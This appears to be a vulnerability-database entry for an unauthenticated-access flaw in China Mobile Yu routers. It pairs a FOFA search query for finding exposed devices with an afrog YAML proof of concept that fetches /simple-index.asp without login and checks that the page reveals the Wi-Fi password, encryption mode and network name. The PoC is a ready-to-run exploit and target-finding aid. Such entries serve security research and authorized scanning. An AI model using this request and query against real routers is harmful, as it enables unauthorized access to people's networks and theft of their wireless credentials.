---
title: 'china-mobile-simple-index-asp-unauth: 中移动禹路由器 simple-index.asp 未授权漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 中移动禹routers
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/china-mobile-simple-index-asp-unauth.yaml
biupoc_url: https://poc.biu.life/ti/R4n4mBUFUJ89dqzm0X4MNE5gGJJ22pqv5eTpQVl5aiccv0ByQsN9WjYVrGZEBh6-RmQO6C7DIcCMjsraKDfrRX6TCnzLt3bqSP0oabcb3LlkRGhTNNZDr1_ROWNCzoMDizEv5HQrPNF1WC0
references:
- https://www.hackjie.com/docs/3243.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/bug-all/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
- https://www.scanv.com/news/vul/detail?id=6481955a97950200110591dd
- https://www.ddosi.org/iot-vulnerability-wiki/
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/IOT%E5%AE%89%E5%85%A8/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%E7%A6%B9%E8%B7%AF%E7%94%B1/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20simple-index.asp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20simple-index.asp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2540.html
- https://github.com/SleepingBag945/dddd
---

# china-mobile-simple-index-asp-unauth: 中移动禹路由器 simple-index.asp 未授权漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R4n4mBUFUJ89dqzm0X4MNE5gGJJ22pqv5eTpQVl5aiccv0ByQsN9WjYVrGZEBh6-RmQO6C7DIcCMjsraKDfrRX6TCnzLt3bqSP0oabcb3LlkRGhTNNZDr1_ROWNCzoMDizEv5HQrPNF1WC0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：中移动禹routers
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中移禹路由器simple-index.asp处存在未授权漏洞，攻击者可以获取后台权限。fofa: title="互联世界 物联未来-登录"

## PoC

```yaml
id: china-mobile-simple-index-asp-unauth

info:
  name: 中移动禹路由器 simple-index.asp 未授权漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    中移禹路由器simple-index.asp处存在未授权漏洞，攻击者可以获取后台权限。
    fofa: title="互联世界 物联未来-登录"
  reference:
    - https://mp.weixin.qq.com/s/nKwgNzSdV6a614IH0IbsLg
  tags: mobile,simple-index,unauth
  created: 2023/05/26

rules:
  r0:
    request:
      method: GET
      path: /simple-index.asp
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'无线密码&nbsp;') &&
      response.body.bcontains(b'加密模式&nbsp;') &&
      response.body.bcontains(b'无线名称&nbsp;')
expression: r0()
```

独立文件：[`pocs/2025/2025_china-mobile-simple-index-asp-unauth-中移动禹路由器-simple-index-asp-未授权漏洞.yaml`](../../pocs/2025/2025_china-mobile-simple-index-asp-unauth-中移动禹路由器-simple-index-asp-未授权漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/china-mobile-simple-index-asp-unauth.yaml
- https://www.hackjie.com/docs/3243.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/bug-all/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
- https://www.scanv.com/news/vul/detail?id=6481955a97950200110591dd
- https://www.ddosi.org/iot-vulnerability-wiki/
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/IOT%E5%AE%89%E5%85%A8/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%E7%A6%B9%E8%B7%AF%E7%94%B1/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20simple-index.asp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20simple-index.asp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2540.html
- https://github.com/SleepingBag945/dddd
